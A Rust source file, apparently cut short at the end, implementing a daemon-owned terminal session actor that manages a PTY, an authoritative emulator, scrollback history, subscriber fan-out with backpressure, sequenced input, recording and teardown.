//! One daemon-owned session: a PTY + the **authoritative** emulator + a
//! bounded history ring + the subscriber fan-out, all owned by a single actor
//! task.
//!
//! The actor is the sole consumer of both the PTY reader channel and the
//! control mailbox, which is what makes the warm-attach ordering guarantee
//! trivial: an `Attach` is processed *between* output chunks, so the snapshot
//! it takes (tagged `seq`) and the subscriber insertion are atomic — the
//! subscriber's first delta is exactly `seq + 1`, no gap, no overlap.
//!
//! Backpressure: each subscriber has a bounded frame channel fed with
//! `try_send`. A full channel marks the subscriber *lagged* and drops further
//! deltas **for it only** (the PTY reader and the authoritative emulator never
//! block on a slow client); once its channel drains below half, it gets a
//! fresh snapshot (`Resync` semantics — an idempotent full repaint) and
//! resumes deltas.

use std::collections::HashMap;
use std::sync::atomic::AtomicU64;
#[cfg(test)]
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};

use tokio::sync::{broadcast, mpsc, oneshot};

use thegn_core::activity_step::Agentness;
use thegn_core::agent_error::{AgentErrorSignatures, AgentErrorState};
use thegn_core::attention::{AttentionTier, PaneAgentState, pane_agent_state};
use thegn_core::config::Config;
use thegn_core::control_wire::EventFrame;
use thegn_core::graveyard::Graveyard;
use thegn_core::history::{AnsiStripper, HistoryBuffer, feed_bytes_to_history_at};
use thegn_core::osc_attention::{AttentionSignal, OscAttentionScanner};
use thegn_core::session_activity::{Observation, SessionActivity};
use thegn_core::term_snapshot::{ScreenSnapshot, SnapCell, SnapColor, encode_ansi};
use thegn_svc::control::{
    AttachKind, AttachReply, ControlError, MAX_PTY_COLS, MAX_PTY_ROWS, RecordSpec, RecordStatus,
    SessionActivityEvent, SessionInfo,
};

use crate::emulator::{AlacrittyEmulator, CellColor, MouseMode, PaneEmulator};
use crate::pane::PaneEvent;
use crate::pane_pty::PtyHandle;
use crate::queries::QueryParser;

use super::tombstone::{TOMBSTONE_HISTORY_LINES, Tombstone};

/// Per-subscriber frame-channel capacity. At the 8 KB PTY read size this
/// bounds a slow client to ~2 MB of queued output before it degrades to
/// snapshot-resync.
const SUB_CHANNEL_CAP: usize = 256;
/// How often a lagged subscriber's drained capacity is checked while the
/// session has no output to drive the normal recovery path.
const SUB_RECOVERY_INTERVAL: std::time::Duration = std::time::Duration::from_millis(50);

/// A slot kept free of payload frames so teardown can always enqueue its
/// terminal `SessionExit`, even when a subscriber's payload queue is full.
const EXIT_CHANNEL_RESERVE: usize = 1;
static NEXT_ATTACHMENT_ID: AtomicU64 = AtomicU64::new(1);

/// Subscriptions (interactive + observer) one session may hold at once. Each
/// costs a snapshot render at attach, a bounded channel and per-output
/// fan-out on this actor, so the bound protects the daemon that owns every PTY.
pub(crate) const MAX_SUBSCRIPTIONS_PER_SESSION: usize = 32;

/// Subscriptions one REMOTE principal (a paired token) may hold on one
/// session. A local principal is exempt: the TUI legitimately holds several.
pub(crate) const MAX_SUBSCRIPTIONS_PER_REMOTE_PRINCIPAL: usize = 8;

/// History lines folded into a warm-attach snapshot (scrollback context).
/// Shared bound for live snapshots and fork handoff context. Tombstones keep
/// their smaller forensic tail, but a fork must receive the same context a
/// fresh warm attach would see.
pub(crate) const SNAPSHOT_HISTORY_LINES: usize = 2_000;

/// Most `(principal, client_id)` input high-water marks one session keeps.
/// A principal may attach under any number of ids over a session's life; the
/// least recently advanced mark is forgotten past this bound, which can at
/// worst re-type one stale replay from a client that has been gone for the
/// time it takes 64 other clients to type (a replay older than the client's
/// 3 s freshness window is never sent anyway).
const MAX_INPUT_SEQUENCE_CLIENTS: usize = 64;

/// One client's input high-water mark and when it last advanced.
#[derive(Debug, Clone, Copy)]
pub(crate) struct InputMark {
    last: u64,
    touched: u64,
}

/// Apply the "advance only forward" rule to one client's mark. Returns
/// `(advanced, last_applied)`: a `seq` at or below the mark is a duplicate (a
/// resend whose first copy already landed, or a stale one overtaken by newer
/// input) and is never typed again, so keystrokes can neither repeat nor be
/// reordered. A `seq` that skips ahead (the intervening input was refused or
/// aged out on the client) still advances: the later input is typed in order
/// and the earlier one is simply never typed.
fn record_input_sequence(
    sequences: &mut HashMap<(String, String), InputMark>,
    principal: &str,
    client_id: &str,
    seq: u64,
) -> (bool, u64) {
    let key = (principal.to_owned(), client_id.to_owned());
    let last = sequences.get(&key).map_or(0, |mark| mark.last);
    if seq <= last {
        return (false, last);
    }
    let touched = sequences
        .values()
        .map(|mark| mark.touched)
        .max()
        .unwrap_or(0)
        .saturating_add(1);
    if !sequences.contains_key(&key) && sequences.len() >= MAX_INPUT_SEQUENCE_CLIENTS {
        let oldest = sequences
            .iter()
            .min_by_key(|(_, mark)| mark.touched)
            .map(|(key, _)| key.clone());
        if let Some(oldest) = oldest {
            sequences.remove(&oldest);
        }
    }
    sequences.insert(key, InputMark { last: seq, touched });
    (true, seq)
}

/// The actor's control mailbox.
pub(crate) enum SessionMsg {
    Attach {
        /// Who owns the subscription (`thegn_svc::control::LOCAL_PRINCIPAL` or
        /// `t:<pairing id>`). Subscriptions are keyed on `(principal,
        /// client_id)`, so a client id is never a capability over another
        /// principal's attach.
        principal: String,
        client_id: String,
        kind: AttachKind,
        rows: u16,
        cols: u16,
        /// Include the scrollback history tail in the snapshot (first attach
        /// of a fresh client emulator); reconnects pass `false` so the tail
        /// isn't duplicated into scrollback the client already holds.
        history: bool,
        reply: oneshot::Sender<Result<AttachReply, ControlError>>,
    },
    /// Remove `client_id`'s subscription. `subscription: None` is the explicit
    /// `sessions.detach` verb (whatever that client holds now); `Some(token)`
    /// is a closing attach connection, which removes the subscription only if
    /// it is still the one that connection created — a same-id reconnect has
    /// replaced it otherwise, and the replacement must stay attached.
    Detach {
        principal: String,
        client_id: String,
        subscription: Option<u64>,
    },
    /// One paste: bracketed and sanitised for the session's CURRENT
    /// bracketed-paste mode, then written to the PTY as a single buffer.
    Paste {
        text: String,
    },
    /// A closing attach connection's detach: removes the subscription only
    /// if `principal`, `client_id` and the server-allocated `attachment_id`
    /// all still match, so it never reaches another principal's
    /// subscription or a replacement that reused the client id.
    DetachAttachment {
        principal: String,
        client_id: String,
        attachment_id: u64,
    },
    Stdin(Vec<u8>),
    SequencedStdin {
        principal: String,
        client_id: String,
        seq: u64,
        bytes: Vec<u8>,
        reply: oneshot::Sender<u64>,
    },
    Resize {
        rows: u16,
        cols: u16,
    },
    Snapshot {
        reply: oneshot::Sender<EventFrame>,
    },
    /// "What is this agent doing *right now*?" — a synchronous level check.
    ///
    /// `wait` asks this after subscribing to the event feed and before blocking
    /// on it. That ordering is the whole correctness argument: subscribe first
    /// so no transition can slip through the gap, then check the level so a
    /// condition that is *already* true resolves immediately instead of waiting
    /// for a transition that will never come.
    Probe {
        reply: oneshot::Sender<ProbeReply>,
    },
    /// Register an output matcher for `wait --until match:<regex>`.
    ///
    /// The actor scans the retained scrollback on receipt — a supervisor that
    /// spawns an agent, does something else, and only then asks to wait must
    /// not deadlock on a line that already scrolled past — and thereafter tests
    /// only newly completed lines.
    WatchOutput {
        re: Box<regex::Regex>,
        reply: oneshot::Sender<u64>,
    },
    HistoryTail {
        reply: oneshot::Sender<String>,
    },
    SearchHistory {
        reply: oneshot::Sender<HistoryBuffer>,
    },
    /// Start/stop/query this session's asciicast recording. The actor owns the
    /// recorder, so recording continues while every client is detached.
    Record {
        spec: RecordSpec,
        reply: oneshot::Sender<Result<RecordStatus, ControlError>>,
    },
    /// Reap a lease that expired in storage. The actor serializes this check
    /// with Attach, so a warm interactive reconnect wins if already accepted.
    ReapExpiredLease {
        reply: oneshot::Sender<bool>,
    },

    /// Stop the exact actor-owned PTY process tree without dropping its PTY.
    Suspend {
        session_id: String,
        pid: u32,
        reply: oneshot::Sender<Result<(), crate::pane_pty::PtyProcessRefusal>>,
    },
    /// Continue the same actor-owned PTY process tree after suspension.
    Resume {
        session_id: String,
        pid: u32,
        reply: oneshot::Sender<Result<(), crate::pane_pty::PtyProcessRefusal>>,
    },
    /// The session's worktree directory moved (`worktrees.rename`): follow it.
    RekeyWorktree(Arc<WorktreeRekey>),
    Kill,
}

/// Request reversible suspension through the session actor mailbox.
#[cfg_attr(
    not(test),
    expect(
        dead_code,
        reason = "the idle-worktree lane wires this actor entry point"
    )
)]
pub(crate) async fn suspend_session(
    msg_tx: &mpsc::Sender<SessionMsg>,
    session_id: String,
    pid: u32,
) -> Result<(), crate::pane_pty::PtyProcessRefusal> {
    let (reply, result) = oneshot::channel();
    msg_tx
        .send(SessionMsg::Suspend {
            session_id,
            pid,
            reply,
        })
        .await
        .map_err(|error| crate::pane_pty::PtyProcessRefusal::Failed(error.to_string()))?;
    result
        .await
        .map_err(|error| crate::pane_pty::PtyProcessRefusal::Failed(error.to_string()))?
}

/// Resume the exact suspended session through its actor mailbox.
#[cfg_attr(
    not(test),
    expect(
        dead_code,
        reason = "the idle-worktree lane wires this actor entry point"
    )
)]
pub(crate) async fn resume_session(
    msg_tx: &mpsc::Sender<SessionMsg>,
    session_id: String,
    pid: u32,
) -> Result<(), crate::pane_pty::PtyProcessRefusal> {
    let (reply, result) = oneshot::channel();
    msg_tx
        .send(SessionMsg::Resume {
            session_id,
            pid,
            reply,
        })
        .await
        .map_err(|error| crate::pane_pty::PtyProcessRefusal::Failed(error.to_string()))?;
    result
        .await
        .map_err(|error| crate::pane_pty::PtyProcessRefusal::Failed(error.to_string()))?
}

/// Test-only: flood PTY turn counter plus (service, flood turns) samples for the quiet actor.
#[cfg(test)]
type FairnessObserver = (Arc<AtomicUsize>, Arc<Mutex<Vec<(&'static str, usize)>>>);

/// The answer to [`SessionMsg::Probe`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct ProbeReply {
    pub state: PaneAgentState,
    /// Whether this session has ever been observed busy. `wait --until idle`
    /// reads it so "wait until the agent finishes" is not answered instantly by
    /// a session that has not started working yet.
    pub ever_busy: bool,
}

/// Live, actor-maintained bits of a session's listing row (the static parts
/// live in [`SessionMeta`]).
#[derive(Debug, Default)]
pub(crate) struct LiveMeta {
    pub rows: u16,
    pub cols: u16,
    pub attached: u32,
    /// Path of the `.cast` file while this session is *actively* being
    /// recorded, surfaced in listings so an attached UI can show a recording
    /// indicator. Cleared when recording stops (the finalized path is still
    /// reported by `sessions.record` status and the tombstone).
    pub recording: Option<String>,
    /// Current harness-error bit, included in the authoritative session-list
    /// snapshot used by reconnecting compositor bridges.
    pub error_active: bool,
    /// Whether the actor identified the launched program as an agent.
    pub agent: bool,
    /// Last state published by the actor; absent for non-agent sessions.
    pub agent_state: Option<PaneAgentState>,
    /// Unix seconds of the last PTY output (stored on the existing output path).
    pub last_output_unix_secs: Option<i64>,
}

/// One completed worktree move, applied to every record that names the old path.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct WorktreeRekey {
    /// Every spelling of the path the worktree had (registered, canonical).
    pub old: Vec<String>,
    pub new: String,
}

impl WorktreeRekey {
    /// Rewrite a session's `worktree` when it names the moved one, and its
    /// `cwd` when that lies in the moved directory. Returns whether either
    /// changed.
    pub(crate) fn apply(&self, worktree: &mut Option<String>, cwd: &mut Option<String>) -> bool {
        let mut changed = false;
        if let Some(path) = worktree
            && self.old.contains(path)
        {
            path.clone_from(&self.new);
            changed = true;
        }
        if let Some(path) = cwd
            && let Some(rest) = self
                .old
                .iter()
                .find_map(|old| std::path::Path::new(path.as_str()).strip_prefix(old).ok())
        {
            // Joining an empty remainder would leave a trailing separator.
            let moved = if rest.as_os_str().is_empty() {
                self.new.clone()
            } else {
                std::path::Path::new(&self.new)
                    .join(rest)
                    .to_string_lossy()
                    .into_owned()
            };
            *path = moved;
            changed = true;
        }
        changed
    }
}

/// The identity of a session, fixed at open except for `worktree` and `cwd`,
/// which follow a renamed worktree ([`WorktreeRekey`]).
#[derive(Debug, Clone)]
pub(crate) struct SessionMeta {
    pub id: String,
    pub worktree: Option<String>,
    pub program: String,
    /// The session was resolved from an explicit `AgentLaunch` request.
    pub agent_launch: bool,
    pub cwd: Option<String>,
    pub created_at_ms: i64,
    /// The PTY child's pid, exposed in listings so a same-host compositor can
    /// capture the pane's live cwd/foreground command from `/proc`.
    pub pid: Option<u32>,
    pub forked_from: Option<String>,
    /// The live session that opened this one (see `OpenSpec::parent_session`).
    pub parent_session: Option<String>,
}

impl SessionMeta {
    pub(crate) fn info(&self, live: &LiveMeta, lease_expires_at: Option<i64>) -> SessionInfo {
        SessionInfo {
            id: self.id.clone(),
            worktree: self.worktree.clone(),
            program: self.program.clone(),
            cwd: self.cwd.clone(),
            rows: live.rows,
            cols: live.cols,
            created_at_ms: self.created_at_ms,
            attached_clients: live.attached,
            error_active: live.error_active,
            lease_expires_at,
            pid: self.pid,
            exited_at_ms: None,
            exit_code: None,
            final_state: None,
            state: live
                .agent_state
                .filter(|_| live.agent)
                .map(|state| state_str(state).to_string()),
            agent: live.agent,
            recording: live.recording.clone(),
            forked_from: self.forked_from.clone(),
            last_output_unix_secs: live.last_output_unix_secs,
            // The open handler's `honoured` echo (WS00-P1-11); listing rows
            // never carry one.
            honoured: Vec::new(),
            provider_sandbox: None,
            parent_session: self.parent_session.clone(),
        }
    }
}

/// Sub-count transitions the daemon's lease bookkeeping listens to: `idle`
/// (last subscriber left — open a relay lease) and busy (first subscriber in —
/// release it).
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct IdleTransition {
    pub session: String,
    pub idle: bool,
}

struct Subscriber {
    principal: String,
    client_id: String,
    attachment_id: u64,
    /// Observers are excluded from the interactive busy-count that drives the
    /// lease bookkeeping — an `Observer` never holds the relay lease open.
    kind: AttachKind,
    tx: mpsc::Sender<EventFrame>,
    lagged: bool,
}

pub(crate) struct SessionActor {
    meta: SessionMeta,
    daemon_id: String,
    live: Arc<Mutex<LiveMeta>>,
    pty: PtyHandle,
    emulator: Box<dyn PaneEmulator>,
    /// Streaming keyboard mode state belongs to this pane and is folded at the
    /// same output chunk boundary as the authoritative emulator.
    mode_parser: QueryParser,
    history: HistoryBuffer,
    history_partial: Vec<u8>,
    history_stripper: AnsiStripper,
    subs: Vec<Subscriber>,
    /// Interactive subscriber count after the last `after_sub_change`, so only
    /// 0↔nonzero transitions signal the lease bookkeeping (observer churn on a
    /// detached session must not refresh its relay grace).
    prev_interactive: u32,
    /// Monotone per-output-chunk sequence; a snapshot at `seq` folds chunks
    /// `..=seq`, the next delta carries `seq + 1`.
    seq: u64,
    /// Test-only count of PTY output turns processed by this actor.
    #[cfg(test)]
    test_output_turns: Option<Arc<AtomicUsize>>,
    /// Test-only observation point for measuring a quiet actor against a
    /// flooding actor's PTY turns.
    #[cfg(test)]
    test_fairness_observer: Option<FairnessObserver>,
    /// Hold teardown immediately before tombstone insertion in ordering tests.
    #[cfg(test)]
    test_burial_gate: Option<(oneshot::Sender<()>, oneshot::Receiver<()>)>,
    /// Per-attach input high-water marks. This state lives for the session
    /// actor and therefore survives socket replacement without global state.
    input_sequences: HashMap<(String, String), InputMark>,
    events: broadcast::Sender<Arc<EventFrame>>,
    idle_tx: mpsc::UnboundedSender<IdleTransition>,
    sessions: Arc<tokio::sync::Mutex<HashMap<String, super::service::SessionEntry>>>,
    /// Where this session goes when it dies, so a late `wait`/`snapshot` still
    /// gets an answer instead of a 404.
    tombs: Arc<tokio::sync::Mutex<Graveyard<Tombstone>>>,
    /// For persisting an attention signal as a notification row — the channel
    /// by which a headless agent's raised hand reaches the sidebar.
    db: super::service::SharedDb,
    /// Per-subscriber channel capacity ([`SUB_CHANNEL_CAP`]; shrunk in tests
    /// to exercise the lag/resync path without megabytes of output).
    sub_cap: usize,

    // ── the supervision signals ──────────────────────────────────────────────
    /// This session's observer of the activity FSM.
    activity: SessionActivity,
    /// Thresholds and the recognized-agent list.
    cfg: Arc<Config>,
    /// Whether this session is running something that can *be* an agent. A
    /// plain shell reports `Idle` forever — the same rule the sidebar's dots
    /// apply, so a terminal never claims to be an agent that finished.
    has_agent: bool,
    /// Raised hand: set by an `OSC 9`/`OSC 777` notification, cleared when the
    /// user answers or the agent resumes on its own.
    attention: Option<AttentionSignal>,
    /// Generation of the raised hand, bumped **in order on the actor loop**
    /// every time the hand goes up or comes down. The `session_attention`
    /// writes ride `spawn_blocking`, which orders nothing between tasks: an
    /// answer typed in the same instant as the signal could otherwise run its
    /// DELETE before the INSERT and leave a hand up that nobody is waiting
    /// behind — the un-clearable nag THE-68 is about, reintroduced. The upsert
    /// task carries the generation it was spawned with and skips the write once
    /// the counter has moved past it.
    attention_gen: Arc<std::sync::atomic::AtomicU64>,
    /// Sequence of raised hands only (never bumped by a clear), stamped in
    /// order on the actor loop. The opt-in audit write is delete-then-insert
    /// on `spawn_blocking`, so two signals in quick succession can run their
    /// tasks out of order; a task whose stamp is no longer the latest skips
    /// the audit write, or the older message would replace the newer one.
    /// Separate from `attention_gen` because an answered hand must
    /// still leave its audit row: the trail records the ask.
    attention_raise_seq: Arc<std::sync::atomic::AtomicU64>,
    /// Paths the worktree had while the current hand was up. The opt-in audit
    /// row keeps the path it was written with, so lowering the hand resolves it
    /// under these too.
    attention_prior_worktrees: Vec<String>,
    osc: OscAttentionScanner,
    /// Scratch for the OSC scanner, reused so a hot output path allocates
    /// nothing in the overwhelmingly common no-signal case.
    osc_signals: Vec<AttentionSignal>,
    /// The last state broadcast on the feed, so transitions are edge-triggered.
    last_state: PaneAgentState,
    /// Live `wait --until match:<regex>` registrations. Pruned as their waiters
    /// time out and drop the receiving end.
    matchers: Vec<(regex::Regex, oneshot::Sender<u64>)>,

    // ── recording (`sessions.record`) ────────────────────────────────────────
    /// The active asciicast recorder, teed in `on_output`. `None` ⇒ the tee is
    /// a single null check (free when off).
    recorder: Option<super::record::Recorder>,
    /// Completion mailbox for recorder workers detached from the actor path.
    recording_done_tx: Option<mpsc::UnboundedSender<super::record::Finished>>,
    /// Path of the current or most-recently-finalized recording, so a `status`
    /// or `stop` call can report where it was written.
    record_last_path: Option<std::path::PathBuf>,
    /// Whether the last recording stopped by hitting `[recording] max_bytes`.
    record_capped: bool,
    /// Why the last recording could not be finalized cleanly, if it couldn't:
    /// the `.cast` on disk is truncated and must not be reported as saved.
    record_truncated: Option<String>,
    /// Raw PTY bytes omitted from the most recent recording under overload.
    record_dropped_bytes: u64,
    /// Generation of the current or most recently finalized recording (0 = none).
    record_generation: u64,
    /// Admission is closed, but the matching worker has not completed yet.
    record_stopping: bool,
    fork_handoff: Option<std::path::PathBuf>,
    /// The launch's `{prompt_file}`, held for the session's whole life: its
    /// shared lock keeps the age sweep off it, and teardown removes it
    /// (THE-3302).
    prompt_file: Option<crate::agent_run::PromptFile>,

    // ── harness-failure classification (THE-89) ─────────────────────────────
    /// The session's current harness-failure state. Set when a completed
    /// history line matches one of [`Self::error_signatures`]; cleared the
    /// next time a chunk completes with no match (the agent resumed).
    error_state: AgentErrorState,
    /// The configured signature list. Defaults are shipped in core; the
    /// operator can empty the list to disable text-based detection entirely
    /// (the daemon's `cfg.notifications.agent_error_signatures`).
    error_signatures: AgentErrorSignatures,
    /// The last `error_active` value that went out on the broadcast feed.
    /// Tracked separately from `last_state` so an error-state transition
    /// publishes on its own (the activity FSM's state word is orthogonal
    /// to whether a banner is showing).
    last_published_error_active: bool,
}

impl SessionActor {
    #[allow(clippy::too_many_arguments)]
    pub(crate) fn new(
        meta: SessionMeta,
        live: Arc<Mutex<LiveMeta>>,
        pty: PtyHandle,
        rows: u16,
        cols: u16,
        events: broadcast::Sender<Arc<EventFrame>>,
        idle_tx: mpsc::UnboundedSender<IdleTransition>,
        sessions: Arc<tokio::sync::Mutex<HashMap<String, super::service::SessionEntry>>>,
        tombs: Arc<tokio::sync::Mutex<Graveyard<Tombstone>>>,
        db: super::service::SharedDb,
        cfg: Arc<Config>,
        fork_handoff: Option<std::path::PathBuf>,
        daemon_id: String,
    ) -> Self {
        let has_agent = meta.agent_launch || is_agent_program(&meta.program, &cfg);
        if has_agent && let Ok(mut live) = live.lock() {
            live.agent = true;
            live.agent_state = Some(PaneAgentState::Idle);
        }
        let error_signatures = AgentErrorSignatures {
            signatures: cfg.notifications.agent_error_signatures.clone(),
        };
        Self {
            emulator: Box::new(AlacrittyEmulator::new(rows, cols, 10_000)),
            mode_parser: QueryParser::default(),
            history: HistoryBuffer::new(10_000),
            history_partial: Vec::new(),
            history_stripper: AnsiStripper::default(),
            subs: Vec::new(),
            prev_interactive: 0,
            seq: 0,
            #[cfg(test)]
            test_output_turns: None,
            #[cfg(test)]
            test_fairness_observer: None,
            #[cfg(test)]
            test_burial_gate: None,
            input_sequences: HashMap::new(),
            events,
            idle_tx,
            sessions,
            tombs,
            db,
            sub_cap: SUB_CHANNEL_CAP,
            activity: SessionActivity::new(unix_now_secs()),
            has_agent,
            cfg,
            attention: None,
            attention_gen: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            attention_raise_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            attention_prior_worktrees: Vec::new(),
            osc: OscAttentionScanner::new(),
            osc_signals: Vec::new(),
            last_state: PaneAgentState::Idle,
            matchers: Vec::new(),
            recorder: None,
            recording_done_tx: None,
            record_last_path: None,
            record_capped: false,
            record_truncated: None,
            record_dropped_bytes: 0,
            record_generation: 0,
            record_stopping: false,
            fork_handoff,
            prompt_file: None,
            error_state: AgentErrorState::default(),
            error_signatures,
            last_published_error_active: false,
            meta,
            daemon_id,
            live,
            pty,
        }
    }

    /// Hand the session its launch's `{prompt_file}` to hold until teardown.
    pub(crate) fn with_prompt_file(mut self, file: Option<crate::agent_run::PromptFile>) -> Self {
        self.prompt_file = file;
        self
    }

    #[cfg(test)]
    pub(crate) fn set_sub_cap(&mut self, cap: usize) {
        self.sub_cap = cap;
    }

    /// The actor task: sole consumer of the PTY reader channel and the control
    /// mailbox until the child exits or the session is killed.
    pub(crate) async fn run(
        mut self,
        mut pane_rx: mpsc::Receiver<PaneEvent>,
        mut msg_rx: mpsc::Receiver<SessionMsg>,
    ) {
        let (recording_done_tx, mut recording_done_rx) = mpsc::unbounded_channel();
        self.recording_done_tx = Some(recording_done_tx);
        // PTY stdin rides a dedicated writer thread: `write_all` blocks once
        // the child stops draining stdin and the kernel's ~64KB PTY buffer
        // fills, and a blocked actor can neither fan out output nor process
        // Kill (the compositor's keep-blocking-I/O-off-the-loop rule applies
        // to the actor task too). Bounded + `try_send` keeps the mailbox
        // live; overflow drops the chunk with one warning per congestion
        // episode — the pane is wedged until the child reads anyway. The
        // thread exits when the sender drops (actor teardown) or the child's
        // side of the PTY dies (write error after kill/exit). Shared with
        // local compositor panes (`crate::pane_writer`); the `DaemonSession`
        // log context keeps `target: "thegn::daemon"` + the session id.
        let mut stdin_tx = {
            let writer = std::mem::replace(&mut self.pty.writer, Box::new(std::io::sink()));
            crate::pane_writer::spawn_stdin_writer(
                writer,
                crate::pane_writer::WriterLog::DaemonSession {
                    session: self.meta.id.clone(),
                },
            )
        };

        // `child_exited` distinguishes a natural child exit (the reader thread
        // already reaped it) from a teardown while the child may still be alive
        // (Kill / mailbox closed) — the latter must actively terminate the PTY
        // child (see below).
        // The activity observer's next deadline, or `None` when the session is
        // settled. Recording completion has its own worker wake, so a finished
        // agent arms no timer at all and a fleet of idle sessions costs nothing
        // until one of them speaks again.
        let mut next_tick = self.activity_deadline();
        let mut next_sub_recovery = None;

        let (exit_code, child_exited): (Option<i32>, bool) = loop {
            let mut activity_woke = false;
            let recording_wake = self
                .recorder
                .as_ref()
                .map(|recorder| recorder.completion_wake());
            tokio::select! {
                ev = pane_rx.recv() => match ev {
                    Some(PaneEvent::Output(_, bytes)) => self.on_output(&bytes),
                    Some(PaneEvent::Exit(_, code)) => break (code, true),
                    // Compositor-relay-only events; a PTY reader never emits them.
                    Some(
                        PaneEvent::SessionFallback(_)
                        | PaneEvent::Reattached(_)
                        | PaneEvent::DaemonOpenFailed(..)
                        | PaneEvent::DaemonOutage(..),
                    ) => {}
                    None => break (None, true), // reader gone ⇒ child already EOF'd
                },
                () = sleep_until_opt(next_tick) => {
                    self.observe_activity();
                    activity_woke = true;
                },
                () = sleep_until_opt(next_sub_recovery) => {
                    self.recover_lagged_subscribers();
                    next_sub_recovery = None;
                }
                () = notified_opt(recording_wake.as_deref()) => {},
                finished = recording_done_rx.recv() => {
                    if let Some(finished) = finished {
                        self.recording_completed(finished);
                    }
                }
                msg = msg_rx.recv() => match msg {
                    Some(SessionMsg::Attach { principal, client_id, kind, rows, cols, history, reply }) => {
                        let r = self.on_attach(principal, client_id, kind, rows, cols, history);
                        let _ = reply.send(r); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                    }
                    Some(SessionMsg::DetachAttachment { principal, client_id, attachment_id }) => {
                        self.on_detach_attachment(&principal, &client_id, attachment_id)
                    }
                    Some(SessionMsg::Detach { principal, client_id, subscription }) => {
                        // Only the EXPLICIT `sessions.detach` verb forgets the
                        // input mark. A closing attach connection (`Some`) must
                        // not: the mark is what stops a resend of input whose
                        // first copy landed but whose ack was lost from being
                        // typed twice after the reconnect.
                        if subscription.is_none() {
                            self.input_sequences
                                .remove(&(principal.clone(), client_id.clone()));
                        }
                        self.on_detach(&principal, &client_id, subscription);
                    }
                    // best-effort: Full (child not reading) or Closed (child's
                    // PTY died) drops the input — `StdinTx` warns once per
                    // congestion episode under the daemon's log target. Only
                    // input the writer accepted counts as an answer: a dropped
                    // keystroke must not lower a raised hand the child never
                    // saw answered (the sequenced path applies the same rule).
                    Some(SessionMsg::Paste { text }) => {
                        let bytes = crate::pane_writer::build_paste_bytes(
                            &text,
                            self.emulator.bracketed_paste(),
                        );
                        if stdin_tx.send(bytes).is_ok() {
                            self.on_input();
                        }
                    }
                    Some(SessionMsg::Stdin(bytes)) => {
                        if stdin_tx.send(bytes).is_ok() {
                            self.on_input();
                        }
                        #[cfg(test)]
                        self.record_fairness_turn("input");
                    }
                    Some(SessionMsg::SequencedStdin { principal, client_id, seq, bytes, reply }) => {
                        let last = self.input_sequences
                            .get(&(principal.clone(), client_id.clone()))
                            .map_or(0, |mark| mark.last);
                        let last = if seq > last && stdin_tx.send(bytes).is_ok() {
                            self.on_input();
                            record_input_sequence(
                                &mut self.input_sequences,
                                &principal,
                                &client_id,
                                seq,
                            ).1
                        } else {
                            last
                        };
                        let _ = reply.send(last); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                    }
                    Some(SessionMsg::Resize { rows, cols }) => self.on_resize(rows, cols),
                    Some(SessionMsg::Snapshot { reply }) => {
                        // One-shot capture (`thegn session snapshot`): full
                        // context, history included.
                        let _ = reply.send(self.snapshot_frame(true)); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                    }
                    Some(SessionMsg::Probe { reply }) => {
                        // Fold an observation first: a level check must reflect
                        // the clock, not the last time something happened to
                        // wake the actor.
                        self.observe_activity();
                        // best-effort: the waiter timed out and dropped its half.
                        let _ = reply.send(ProbeReply {
                            state: self.state(),
                            ever_busy: self.activity.ever_busy(),
                        });
                    }
                    Some(SessionMsg::WatchOutput { re, reply }) => self.on_watch(*re, reply),
                    Some(SessionMsg::HistoryTail { reply }) => {
                        let tail = self
                            .emulator
                            .scrollback_text(SNAPSHOT_HISTORY_LINES, true)
                            .map(|lines| lines.join("\n"))
                            .unwrap_or_else(|| {
                                let len = self.history.len();
                                let start = len.saturating_sub(SNAPSHOT_HISTORY_LINES);
                                (start..len)
                                    .filter_map(|i| self.history.get(i))
                                    .collect::<Vec<_>>()
                                    .join("\n")
                            });
                        // best-effort: the fork request may have timed out.
                        let _ = reply.send(tail);
                    }
                    Some(SessionMsg::SearchHistory { reply }) => {
                        if reply.send(self.history.clone()).is_err() {
                            tracing::trace!("session search requester went away");
                        }
                    }
                    Some(SessionMsg::Record { spec, reply }) => {
                        let _ = reply.send(self.on_record(spec)); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                    }
                    Some(SessionMsg::ReapExpiredLease { reply }) => {
                        let should_reap = !self
                            .subs
                            .iter()
                            .any(|sub| sub.kind == AttachKind::Interactive);
                        let _ = reply.send(should_reap); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                        if should_reap {
                            break (None, false);
                        }
                    }

                    Some(SessionMsg::Suspend { session_id, pid, reply }) => {
                        let result = Self::on_suspend(self.owned_process(&session_id, pid), pid).await;
                        let _ = reply.send(result); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                    }
                    Some(SessionMsg::Resume { session_id, pid, reply }) => {
                        let result = Self::on_resume(self.owned_process(&session_id, pid), pid).await;
                        let _ = reply.send(result); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                    }
                    Some(SessionMsg::RekeyWorktree(rekey)) => self.on_rekey_worktree(&rekey),
                    Some(SessionMsg::Kill) | None => break (None, false),
                },
            }
            self.finalize_done_recording();
            let refreshed_tick = self.activity_deadline();
            next_tick = if activity_woke {
                refreshed_tick
            } else {
                earlier_deadline(next_tick, refreshed_tick)
            };
            if self.subs.iter().any(|sub| sub.lagged) {
                next_sub_recovery
                    .get_or_insert_with(|| tokio::time::Instant::now() + SUB_RECOVERY_INTERVAL);
            } else {
                next_sub_recovery = None;
            }
        };

        // Teardown while the child may still be alive (Kill / mailbox closed):
        // actively terminate the PTY child. Dropping the master alone won't hang
        // up the tty — the reader thread holds a cloned fd, so the pty stays
        // open until the child exits — and a daemon-persistent bwrap pane no
        // longer carries `--die-with-parent`, so nothing else reaps the
        // sandbox. bwrap is PID 1 of its namespace, so terminating it collapses
        // the whole namespace. The shared process owner serializes this with
        // the reader's natural-exit teardown.
        super::pty_diagnostics::record(
            &self.daemon_id,
            &self.meta.id,
            self.meta.pid,
            "terminating",
            None,
        );
        if !child_exited {
            self.pty.process.terminate_and_reap_off_runtime().await;
        }
        drop(pane_rx);
        self.pty.reader.join_off_runtime().await;
        // The process tree is stopped before closing the actor's PTY writer;
